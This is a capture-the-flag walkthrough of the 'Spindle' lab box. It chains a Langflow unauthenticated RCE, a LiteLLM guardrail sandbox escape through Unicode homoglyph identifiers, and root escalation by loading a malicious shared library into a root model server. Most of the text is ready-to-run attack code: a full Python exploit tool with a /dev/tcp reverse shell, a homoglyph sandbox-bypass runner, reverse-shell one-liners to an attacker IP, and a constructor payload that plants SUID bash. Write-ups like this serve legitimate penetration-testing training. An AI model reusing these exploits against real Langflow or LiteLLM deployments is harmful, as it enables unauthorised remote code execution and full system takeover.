# Spindle

## Find Open Ports and Services Running on the Target IP

Lab context: target `<target_ip>`, attacker tun0 `<attacker_ip>`. Other masked placeholders used below: `<docker_host_ip>` (the Docker default gateway reaching the host, i.e. `172.17.0.1`), `<litellm_key>` (the LiteLLM API/master key), and `<superuser_jwt>` (Langflow auto-login token). Flag values are omitted throughout.

Command:

```bash
nmap -sC -sV <target_ip> -oA nmap_output
```

The scan reveals two services:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.2p1 Ubuntu 2ubuntu3.8 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.28.3 (Ubuntu)
|_http-server-header: nginx/1.28.3 (Ubuntu)
|_http-title: Did not follow redirect to http://spindle.htb/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

- Port 80 doesn't serve content directly — it **redirects to the vhost `spindle.htb`**. That name is the real entry point; add it to your hosts file or the app never loads.
- `22/tcp` OpenSSH is modern (10.2p1) and credential-less here — it's not the way in. The whole box lives behind the web service.
- Only two ports. That is deliberate: everything after the foothold is **internal** (a Langflow container, a LiteLLM gateway on the Docker host, and a root model server on loopback) and only surfaces once you're executing code on the box.

Pin the vhost:

```bash
echo "<target_ip> spindle.htb" | sudo tee -a /etc/hosts
```

---

## Fingerprint the Web Application

Command:

```bash
whatweb http://spindle.htb/
curl -s http://spindle.htb/ | grep -i title
```

```text
http://spindle.htb/ [200 OK] HTML5, HTTPServer[nginx/1.28.3 (Ubuntu)], Script[module], Title[Langflow]
<title>Langflow</title>
```

The app is **Langflow** — a low-code builder for LLM/agent workflows, with a Python/FastAPI backend. Langflow has a long history of unauthenticated RCEs, so the version is everything:

```bash
curl -s http://spindle.htb/api/v1/version; echo
```

```text
{"version":"1.10.0","main_version":"1.10.0","package":"Langflow"}
```

- **1.10.0** sits in the affected range for the auto-login → code-validation chain.
- Don't reach for the old CVE-2025-3248 (`validate/code` with no auth) — that endpoint was locked behind authentication in 1.3.0. On 1.10.0 you need to get a token first.

---

## Foothold — Langflow Unauthenticated RCE (CVE-2026-9198)

The chain is two bugs stitched together: an endpoint that hands out a **superuser token to anyone**, and a code-validation endpoint that **executes** the Python you submit.

First, collect the free token — no credentials required:

```bash
curl -s http://spindle.htb/api/v1/auto_login; echo
```

```text
{"access_token":"<superuser_jwt>","refresh_token":null,"token_type":"bearer"}
```

- `LANGFLOW_AUTO_LOGIN=true` on this deployment means `/api/v1/auto_login` returns a valid **superuser** JWT to an unauthenticated caller. That token is the key to every authenticated endpoint.

`POST /api/v1/validate/code` compiles and evaluates a submitted function. The trick: **default-argument values are evaluated at function-definition time**, so execution happens just by defining the function. Command output comes back by raising an exception whose text the endpoint echoes (it lands in `function.errors[0]`).

I wrapped the whole chain in a single tool — it pulls the unauth token, then either runs one command (output via the raised-exception channel) or fires a detached reverse shell:

```python
#!/usr/bin/env python3
"""
CVE-2026-9198 — Langflow unauth RCE chain (auto_login superuser token -> validate/code exec)
Confirmed against Langflow 1.10.0.

Usage:
  python3 spindle_exploit.py -t http://spindle.htb --cmd "id"
  python3 spindle_exploit.py -t http://spindle.htb --shell <attacker_ip> 8888
"""
import argparse, json, sys, urllib.request, urllib.error

def http(method, url, data=None, token=None):
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = "Bearer " + token
    body = json.dumps(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=body, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return r.getcode(), r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")

def get_token(base):
    code, resp = http("GET", base + "/api/v1/auto_login")
    try:
        tok = json.loads(resp).get("access_token")
    except Exception:
        tok = None
    if not tok:
        print("[-] auto_login did not return a token:\n" + resp); sys.exit(1)
    print("[+] Got superuser token (unauth): " + tok[:40] + "...")
    return tok

def run_cmd(base, token, command):
    # Output exfil: default-arg eval -> exec() -> raise Exception(<cmd output>)
    inner = ("raise Exception(__import__('subprocess')."
             "check_output(%r, shell=True, stderr=__import__('subprocess').STDOUT))" % command)
    code = "def _f(a=exec(%r)):\n    pass" % inner
    _, resp = http("POST", base + "/api/v1/validate/code", {"code": code}, token)
    return resp

def rev_shell(base, token, lhost, lport):
    command = "setsid bash -c 'bash -i >& /dev/tcp/%s/%s 0>&1' &" % (lhost, lport)
    code = "def _f(a=__import__('os').system(%r)):\n    pass" % command
    print("[*] Firing reverse shell to %s:%s (catch it on your listener)" % (lhost, lport))
    try:
        _, resp = http("POST", base + "/api/v1/validate/code", {"code": code}, token)
        print("[*] Response:\n" + resp)
    except Exception as e:
        print("[*] Request returned/err (shell may still have fired): %s" % e)

if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("-t", "--target", required=True, help="base url e.g. http://spindle.htb")
    p.add_argument("--cmd", help="run a single command and print output")
    p.add_argument("--shell", nargs=2, metavar=("LHOST","LPORT"), help="reverse shell")
    a = p.parse_args()
    base = a.target.rstrip("/")
    token = get_token(base)
    if a.cmd:
        print("[*] Running: %s\n" % a.cmd)
        print(run_cmd(base, token, a.cmd))
    elif a.shell:
        rev_shell(base, token, a.shell[0], a.shell[1])
    else:
        print("[*] Token only. Use --cmd or --shell.")
```

Confirm execution:

```bash
python3 spindle_exploit.py -t http://spindle.htb --cmd id
```

```text
[+] Got superuser token (unauth): <superuser_jwt>
{"imports":{"errors":[]},"function":{"errors":["b'uid=1000(user) gid=0(root) groups=0(root)\\n'"]}}
```

- You're executing as **`uid=1000(user)`** — note `gid=0(root)`, though it isn't what wins the box.

Catch a shell:

```bash
# listener
nc -lvnp 8888
# fire the detached reverse shell
python3 spindle_exploit.py -t http://spindle.htb --shell <attacker_ip> 8888
```

```text
user@952f7dc9f296:/app$
```

- The hostname (`952f7dc9f296`) and `/app` working dir tell you immediately: **you're inside the Langflow Docker container**, not on the host. `/home` is empty here — the user flag is elsewhere.

> Stabilise the shell: `python3 -c 'import pty;pty.spawn("/bin/bash")'`, then `Ctrl-Z`, `stty raw -echo; fg`, `export TERM=xterm`.

---

# Lateral Movement

## Enumerate the Container — Find the Pivot

A container foothold means asking "what does this container talk to?" The environment answers it:

```bash
env
```

```text
OPENAI_API_KEY=<litellm_key>
OPENAI_API_BASE=http://<docker_host_ip>:4000/v1
LANGFLOW_AUTO_LOGIN=true
LANGFLOW_SKIP_AUTH_AUTO_LOGIN=true
```

- `<docker_host_ip>` is the **Docker host gateway**; port `4000` + a `/v1` path is the signature of a **LiteLLM** AI gateway running on the host.
- `OPENAI_API_KEY=sk-...` is the key Langflow uses to talk to LiteLLM — almost certainly its master key.
- The `AUTO_LOGIN` flags explain why `auto_login` handed us a token for free.

Fingerprint the gateway (the container can reach it; your attacker box cannot — it's host-internal):

```bash
python3 -c "import urllib.request as u;print(u.urlopen('http://<docker_host_ip>:4000/health/readiness',timeout=5).read().decode())"
```

```text
{"status":"healthy","db":"Not connected","litellm_version":"1.83.3",
 "success_callbacks":[... "SkillsInjectionHook" ...]}
```

- **LiteLLM 1.83.3**, and crucially `"db":"Not connected"` — with no database, LiteLLM's virtual-key auth collapses and the key we hold behaves as **proxy_admin**.
- A non-standard callback, `SkillsInjectionHook`, is custom to this box — a hint the intended path goes through LiteLLM.

---

## Map the LiteLLM Custom-Code Guardrail Sandbox

LiteLLM 1.83.3 exposes `POST /guardrails/test_custom_code`, which executes an admin-supplied `apply_guardrail(inputs, request_data, input_type)` function. It is "sandboxed" by a **source-level deny-list** of dangerous names. Map exactly what survives in the namespace with a probe (run from the container):

```python
import urllib.request, urllib.error, json
BASE="http://<docker_host_ip>:4000"
KEY="<litellm_key>"
H={"Authorization":"Bearer "+KEY,"Content-Type":"application/json"}
def test(code):
    body={"custom_code":code,"test_input":{"messages":[{"role":"user","content":"x"}]}}
    r=urllib.request.Request(BASE+"/guardrails/test_custom_code",
        data=json.dumps(body).encode(),headers=H,method="POST")
    try:
        with urllib.request.urlopen(r,timeout=20) as resp: return resp.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.read().decode(errors="replace")
names="str type int float bool list dict tuple set len open object getattr globals vars dir exec eval".split()
present=[]; blocked=[]; absent=[]
for n in names:
    code=("def apply_guardrail(inputs, request_data, input_type):\n"
          "    return 'VAL='+str(%s)[:40]\n" % n)
    r=test(code)
    if '"success":true' in r or 'VAL=' in r: present.append(n)
    elif 'not allowed' in r: blocked.append(n)
    elif 'not defined' in r: absent.append(n)
print("PRESENT:", present); print("BLOCKED:", blocked); print("ABSENT :", absent)
```

```text
PRESENT: ['str', 'int', 'float', 'bool', 'list', 'dict', 'len']
ABSENT : ['type', 'tuple', 'set', 'open', 'object', ...]
# plus: import/__import__/exec/eval/getattr/globals/vars/dir/__class__/__subclasses__/
#       __builtins__/__globals__/__getattribute__ ... all BLOCKED by name
```

- The return dict's `message`/`reason` fields are echoed back — your read-out channel.
- `test_input` must be a **dict**, e.g. `{"messages":[{"role":"user","content":"x"}]}`.
- It even flags a blocked token inside a string literal (`'pre__class__post'` → violation), **but** a split literal (`'__sub'+'classes__'`) passes — proof the matcher is a raw-text substring scan, not an AST walk.

---

## Code Execution via Homoglyph Filter Bypass

The filter matches **raw source bytes**, but CPython's tokenizer **NFKC-normalizes identifiers at parse time**. Replace one ASCII letter of a blocked attribute name with a math sans-serif homoglyph (e.g. `c` → `U+1D5BC`): the regex never sees `__class__`, yet Python resolves it normally. That reopens the classic `object.__subclasses__()` escape to reach `subprocess.Popen`.

This runner builds the homoglyph payload at runtime with `chr()` (so the source stays pure ASCII and survives any paste), and turns the guardrail into a `cmd → output` shell. The container has no outbound internet, so **paste it into a file there** (e.g. `cat > /tmp/r.py` and paste, or `echo <base64> | base64 -d > /tmp/r.py`) rather than downloading it. Run it from **inside the Langflow container** (it reaches `<docker_host_ip>:4000`); it executes as `litellm` on the host:

```python
#!/usr/bin/env python3
# Run from INSIDE the Langflow container (reaches <docker_host_ip>:4000).
# LiteLLM 1.83.3 custom-code-guardrail RCE via homoglyph filter bypass. Exec as user 'litellm'.
# Usage: python3 litellm_rce.py <shell command ...>
import urllib.request, urllib.error, json, sys

BASE="http://<docker_host_ip>:4000"
KEY="<litellm_key>"
H={"Authorization":"Bearer "+KEY,"Content-Type":"application/json"}
C=chr(0x1D5BC); B=chr(0x1D5BB); S=chr(0x1D5CC)   # homoglyph c,b,s -> NFKC ascii

def run(cmd):
    code=("def apply_guardrail(inputs, request_data, input_type):\n"
          "    o = ().__"+C+"lass__.__"+B+"ase__\n"
          "    out=b''\n"
          "    for k in o.__"+S+"ubclasses__():\n"
          "        if k.__name__=='Popen':\n"
          "            out=k("+repr(cmd)+",shell=True,stdout=-1,stderr=-1).communicate()[0]\n"
          "            break\n"
          "    return {'action':'allow','message':out.decode('utf-8','replace')}\n")
    body={"custom_code":code,"test_input":{"messages":[{"role":"user","content":"x"}]}}
    r=urllib.request.Request(BASE+"/guardrails/test_custom_code",data=json.dumps(body).encode(),headers=H,method="POST")
    try:
        resp=urllib.request.urlopen(r,timeout=40).read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        resp=e.read().decode(errors="replace")
    try:
        j=json.loads(resp)
        if j.get("result") and "message" in j["result"]:
            return j["result"]["message"]
        return resp
    except Exception:
        return resp

if __name__=="__main__":
    cmd=" ".join(sys.argv[1:]) or "id"
    sys.stdout.write(run(cmd))
```

```bash
python3 litellm_rce.py id
```

```text
uid=1001(litellm) gid=1001(litellm) groups=1001(litellm)
```

- The effective payload is `().__𝖼lass__.__𝖻ase__.__𝗌ubclasses__()` — one homoglyph per blocked dunder (code points `0x1D5BC`→`c`, `0x1D5BB`→`b`, `0x1D5CC`→`s`, each NFKC-normalizing to ASCII).
- `register_custom_ops_library`/`Popen` etc. are not on the deny-list — only the introspection primitives are, and homoglyphs walk right past them.
- The guardrail enforces a **5-second execution limit**, so keep commands short and detach anything long-running (reverse shells) with `setsid`.

---

## Retrieve User Flag

The foothold identity on the host is `litellm`, and the flag is group-readable:

```bash
python3 litellm_rce.py 'ls -l /home/litellm/user.txt; cat /home/litellm/user.txt'
```

- `user.txt` is `root:litellm 640` — owned by root, **readable by the `litellm` group**, which is exactly who we execute as.

User flag retrieved.

For comfortable privesc enumeration, pop a detached reverse shell as `litellm` on the host (again `setsid`, to survive the guardrail's 5s kill):

```bash
python3 litellm_rce.py "setsid bash -c 'bash -i >& /dev/tcp/<attacker_ip>/9001 0>&1' &"
```

```text
litellm@spindle:/opt/litellm$
```

---

# Privilege Escalation

## Enumerate Local Services

A new shell means starting over — processes, services, and what runs as root:

```bash
id; sudo -l 2>/dev/null
ps aux | grep -iE 'litellm|spindle|python' | grep -v grep
ls -la /opt
```

```text
# sudo: not allowed.  SUID: all stock.  But in the process list:
litellm  /opt/litellm/venv/bin/litellm --config /opt/litellm/config.yaml --host <docker_host_ip> --port 4000
root     /opt/spindle/model-loader/venv/bin/python3 /opt/spindle/model-loader/model_server.py   <-- ROOT
spindle  /app/.venv/bin/python3 ... langflow run --host 0.0.0.0 --port 7860
```

- Langflow runs as `spindle`, LiteLLM as `litellm` — but there is a **custom model server running as root**: `/opt/spindle/model-loader/model_server.py`. That's the target.

Read the root service (the dir is world-readable); the loader is the interesting part:

```python
from load_model import MODEL_ROOT, PACKAGE, MANIFEST, inside

def _load():
    manifest = json.loads(MANIFEST.read_text())
    ...
    for relative in manifest.get("custom_ops", []):
        library = (PACKAGE / relative).resolve()
        if not inside(library): raise SystemExit("custom op path escapes package")
        opts.register_custom_ops_library(str(library))      # dlopen()s a .so AS ROOT
    sess = ort.InferenceSession(str(model_path), sess_options=opts, ...)
    tok = AutoTokenizer.from_pretrained(str(PACKAGE))
```

- `register_custom_ops_library()` **`dlopen()`s a shared object** listed in the package manifest — and a library's constructor runs on load. Since the process is root, that constructor runs **as root**.

---

## Find the Writable Package and the Auto-Trigger

`load-model.sh` reveals the manifest path, and two systemd units wire it up:

```bash
cat /opt/spindle/model-loader/load-model.sh
cat /etc/systemd/system/spindle-model-loader.path
cat /etc/systemd/system/spindle-model-loader.service
ls -la /var/lib/spindle/models/current
```

```text
# load-model.sh
MANIFEST=/var/lib/spindle/models/current/manifest.json

# spindle-model-loader.path  — watches the manifest
[Path]
PathChanged=/var/lib/spindle/models/current/manifest.json
Unit=spindle-model-loader.service

# spindle-model-loader.service — restarts the ROOT model server
[Service]
Type=oneshot
ExecStart=/bin/systemctl restart spindle-model-server.service

# the package directory
drwxrwx--- 2 litellm litellm 4096 /var/lib/spindle/models/current
```

Three facts combine into a clean root primitive:

- The model server (`spindle-model-server.service`) runs as **`User=root`** and `dlopen()`s `custom_ops` libraries from the package.
- The package dir `/var/lib/spindle/models/current/` is **owned by `litellm`** (`drwxrwx---`) — we can write the manifest and drop files.
- A **systemd path-unit restarts the root server whenever `manifest.json` changes**. We don't need any privileged command to trigger the reload — just touch the file we already control.

---

## Build the Malicious custom_ops Library

`gcc` is present on the host, so compile a library whose constructor runs our payload. The exported `RegisterCustomOps` stub makes `register_custom_ops_library()` succeed so the server loads cleanly instead of crash-looping:

```c
// evil.c
#include <stdlib.h>
__attribute__((constructor))void i(){system("cp /bin/bash /tmp/rb;chmod 4755 /tmp/rb;cp /root/root.txt /tmp/rf;chmod 644 /tmp/rf");}
void*RegisterCustomOps(void*o,void*a){return 0;}
```

```bash
gcc -shared -fPIC -o /var/lib/spindle/models/current/evil.so evil.c
ls -la /var/lib/spindle/models/current/evil.so
```

```text
-rwxr-xr-x 1 litellm litellm 15568 /var/lib/spindle/models/current/evil.so
```

> `inside()` only requires the `.so` to resolve **within** the package dir — placing `evil.so` directly in `current/` passes the check. Keep the existing `model.onnx` and tokenizer files; we only add a `custom_ops` entry.

---

## Trigger and Obtain Root

Rewrite the manifest to reference the library — identical to the original except for the added `custom_ops` entry. The write itself fires the path-unit:

```bash
cat > /var/lib/spindle/models/current/manifest.json <<'EOF'
{
  "name": "spindle-distilgpt2",
  "format": "onnx",
  "model": "model.onnx",
  "source": "SmolLM2-135M-Instruct",
  "revision": "patched-no-kv-cache",
  "runtime": "onnxruntime",
  "inputs": {
    "input_ids": [[1, 5765, 28, 318, 257]],
    "attention_mask": [[1, 1, 1, 1, 1]],
    "position_ids": [[0, 1, 2, 3, 4]]
  },
  "custom_ops": ["evil.so"]
}
EOF
```

```text
PathChanged → spindle-model-loader.service → systemctl restart spindle-model-server.service (root)
            → _load() → register_custom_ops_library("evil.so") → dlopen() → constructor runs as root
```

Give it a few seconds, then collect the results:

```bash
ls -la /tmp/rb /tmp/rf
/tmp/rb -p
id
```

```text
-rwsr-xr-x 1 root root 1540520 /tmp/rb
-rw-r--r-- 1 root root      33 /tmp/rf
uid=0(root) gid=0(root) groups=0(root)
```

- The `.so` constructor ran as root: `/tmp/rb` is now **SUID-root bash**, and `/tmp/rb -p` preserves the privileges for an interactive root shell.

> When driving this from a raw reverse shell instead of a clean terminal, the LiteLLM runner above was dropped on the host as `/tmp/r.py` and invoked as `python3 /tmp/r.py '<command>'` — same body, each command kept under the guardrail's 5-second limit.

---

## Retrieve Root Flag

```bash
cat /root/root.txt
```

Root flag retrieved.

> Cleanup: the manifest now permanently references `evil.so`, so it re-fires on every model-server restart. To leave the box tidy, restore `"custom_ops": []` and remove `evil.so`, `/tmp/rb`, and `/tmp/rf`.

---

# Attack Chain

```text
External services (SSH 22 + HTTP 80 → spindle.htb)
  → Langflow 1.10.0
  → GET /api/v1/auto_login (unauth superuser token)
     + POST /api/v1/validate/code (default-arg exec)  [CVE-2026-9198]
  → reverse shell as user@langflow-container
  → env leaks LiteLLM gateway (<docker_host_ip>:4000, key, db not connected)
  → LiteLLM 1.83.3 /guardrails/test_custom_code
     → source deny-list sandbox bypassed via UNICODE HOMOGLYPH (NFKC)
     → ().__class__.__base__.__subclasses__() → Popen → exec as litellm on HOST
  → user.txt (/home/litellm/user.txt, root:litellm 640)
  → root model server dlopen()s manifest custom_ops .so (register_custom_ops_library)
     + /var/lib/spindle/models/current writable by litellm
     + systemd .path unit restarts the ROOT server on manifest change
  → drop evil.so + edit manifest → root dlopen → SUID bash → Root
```